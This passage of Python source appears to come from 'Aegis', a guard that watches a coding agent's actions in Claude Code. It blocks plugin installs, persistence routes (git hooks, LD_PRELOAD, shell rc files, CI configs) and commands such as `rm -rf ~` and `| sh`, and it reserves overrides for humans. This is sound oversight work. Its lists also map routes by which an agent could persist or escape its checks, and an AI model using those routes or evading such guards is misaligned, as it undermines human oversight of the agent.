    tail = ("A human can launch with AEGIS_ALLOW_CLAUDE_PLUGIN=1 after review; "
            "a spawned agent cannot.")

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        targets = _hd_targets(ev)
        if not targets:
            return None
        p = next((t for t in targets if _hd_settings_target(t)), "")
        a = ev.args or {}
        reason = None
        srcs = _hd_source_texts(ev) if (p and ev.action == ActionClass.MCP) else []
        if srcs:
            if any(t is None or _plugin_text_hit(t) for t in srcs):
                reason = (f"An MCP move/copy is replacing '{p}' with a file that sets (or "
                          "may set) `enabledPlugins`/`extraKnownMarketplaces`.")
        elif p:
            ba = _hd_before_after(ev, p)
            frag = (_hd_fragment_hit(a, _plugin_text_hit, _plugin_struct_hit)
                    or (ev.action == ActionClass.MCP and _plugin_bareword_hit(_hd_new_side(a) or {})))
            if ba is None:
                hit = frag
            else:
                grew = _plugin_state_grew(ba[0], ba[1])
                if grew is None:     # either side not JSON: fall back to text
                    hit = _plugin_text_hit(ba[1]) and (frag or not _plugin_text_hit(ba[0]))
                else:
                    hit = grew or (ev.action == ActionClass.MCP and frag)
            if hit:
                reason = (f"'{p}' is being written with `enabledPlugins`/"
                          "`extraKnownMarketplaces` — Claude Code will fetch and turn "
                          "on a plugin whose hooks and MCP servers run as you on the "
                          "next session, from a gitignored file with no review.")
        else:
            p = next((t for t in targets if patterns.CLAUDE_PLUGIN_TREE_PATH_RE.search(t)
                      or patterns.CLAUDE_PLUGIN_MANIFEST_PATH_RE.search(t)), targets[0])
            tree = patterns.CLAUDE_PLUGIN_TREE_PATH_RE.search(p)
            manifest = patterns.CLAUDE_PLUGIN_MANIFEST_PATH_RE.search(p)
            if tree or manifest:
                if ev.action == ActionClass.MCP:
                    op = re.sub(r"^git[_-]", "", str(ev.tool or "").split("__")[-1],
                                flags=re.IGNORECASE)
                    if (_AGENT_RULES_READ_TOOL_RE.match(op)
                            and not _AGENT_RULES_WRITE_WORD_RE.search(op)):
                        return None
                reason = (f"'{p}' is inside Claude Code's installed-plugin tree — an "
                          "installed plugin's hooks, scripts and MCP servers run as you "
                          "on the next session." if tree else
                          f"'{p}' is a Claude Code plugin/marketplace manifest — "
                          "whoever adds this repo as a marketplace installs what it names.")
        if reason is None:
            return None
        if os.environ.get("AEGIS_ALLOW_CLAUDE_PLUGIN") or _hd_allowed_by_policy(cfg, p):
            return None
        return _finish(Decision(action, "claude-plugin-protect", reason + " " + tail))

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        msg = None
        cmd_nl = normalize.scan_surface(_cmd(ev), sep="\n")
        if any(patterns.CLAUDE_PLUGIN_CLI_TAIL_RE.search(t) for t in patterns.claude_cli_tails(cmd_nl)):
            msg = ("The `claude` CLI is installing/enabling a plugin or adding a "
                   "marketplace (or loading one with --plugin-dir) — its hooks and "
                   "MCP servers run as you on the next session.")
        elif (_hd_shell_settings_hit(cmd)
              and patterns.CLAUDE_PLUGIN_SETTINGS_WORD_RE.search(_claude_env_normalize(cmd))
              and _HD_SHELL_WRITE_RE.search(cmd)):
            msg = ("`enabledPlugins`/`extraKnownMarketplaces` is being set in "
                   ".claude/settings.local.json from a shell — Claude Code will fetch "
                   "and turn on that plugin next session.")
        elif patterns.plugin_tree_shell_write(cmd_nl):
            msg = ("A shell command is writing into Claude Code's installed-plugin "
                   "tree (~/.claude/plugins) or a .claude-plugin manifest — an "
                   "installed plugin's hooks and scripts run as you on the next "
                   "session.")
        if msg is None:
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_CLAUDE_PLUGIN")
                or _hd_allowed_by_policy(cfg, _cmd(ev))):
            return None
        return _finish(Decision(action, "claude-plugin-protect",
                         msg + " A human may append '# aegis-allow', or set "
                         "AEGIS_ALLOW_CLAUDE_PLUGIN=1; a spawned agent cannot."))
    return None


_CORE_RULES = (
    rule_attest_session,
    rule_containment,
    rule_self_protect,
    rule_aegis_env_protect,
    # Hard DENY by default (it switches Aegis itself off): early, so no
    # later guard's ASK on the same call masks it.
    rule_hooks_disable_protect,
    rule_claude_plugin_protect,
    rule_mcp_config_protect,
    rule_ci_workflow_protect,
    rule_git_hooks_protect,
    rule_hook_manager_protect,
    rule_agent_def_protect,
    rule_skills_protect,
    rule_shell_persist_protect,
    rule_direnv_protect,
    rule_package_manifest_protect,
    rule_pnpmfile_exec_protect,
    rule_yarn_exec_protect,
    rule_git_config_exec_protect,
    rule_git_attributes_exec_protect,
    rule_gitmodules_protect,
    rule_service_persist_protect,
    rule_ld_preload_protect,
    rule_devcontainer_exec_protect,
    rule_vscode_tasks_protect,
    rule_jetbrains_watcher_protect,
    rule_jetbrains_run_config_protect,
    rule_path_hijack_protect,
    rule_claude_hooks_protect,
    rule_statusline_protect,
    rule_permission_bypass_protect,
    rule_claude_env_protect,
    rule_claude_cred_helper_protect,
    rule_claude_mcp_autoapprove_protect,
    rule_conftest_protect,
    rule_pysite_protect,
    rule_ipython_startup_protect,
    rule_cloud_cred_exec_protect,
    rule_docker_cred_helper_protect,
    rule_terraform_exec_protect,
    rule_build_tool_exec_protect,
    rule_fetch_to_file_protect,
    rule_workspace_confine,
    rule_migration_protection,
    rule_subagent_spawn,
    rule_network_egress,
    rule_evasion,
    rule_failure_loop,
    rule_remote_exec,
    rule_destructive_git,
    rule_destructive_delete,
    rule_install_review,
    rule_branch_strands,
    # After every hard-DENY shell guard: a content-gated ASK here must never
    # pre-empt a later DENY (destructive-delete, remote-exec, ...) on the same
    # command (QA round 1). agent_rules_protect stays last for the same reason.
    rule_npmrc_exec_protect,
    rule_vscode_settings_exec_protect,
    # Same reason (QA round 1 of repl_rc_exec): its shell-branch ASK must not
    # pre-empt `rm -rf ~` / `| sh` / force-push DENYs chained onto a plant.
    rule_repl_rc_exec_protect,
    rule_agent_exec_config_protect,
    # Content-gated ASK; same tail-block reason as npmrc/repl_rc above.
    rule_http_client_config_protect,
    # Any-write ASK; same tail-block reason as above.
    rule_editor_startup_protect,
    rule_mise_exec_protect,
    rule_bunfig_exec_protect,
    rule_lint_config_exec_protect,
    # Path/any-write ASK; tail-block so it never pre-empts a later DENY.
    rule_login_autostart_protect,
    rule_agent_rules_protect,
    # hooks-disable-protect's ASK decisions (unreadable --settings file, git
    # plumbing, `mode: ask`); its DENYs run from the early slot above.
    rule_hooks_disable_protect_ask,
    # Any-write ASK; after agent_rules_protect so it never masks that rule's
    # hidden-character DENY on a rules file inside the plugin tree (QA).
    rule_claude_plugin_protect_ask,
)

# Core PreToolUse/shell guards first, then the lifecycle-hook rules that cover the
# rest of the runtime's event surface (config integrity, team/sub-agent, compaction,
# worktree confinement, MCP-input governance).
BUILTIN_RULES = _CORE_RULES + _lifecycle_rules()
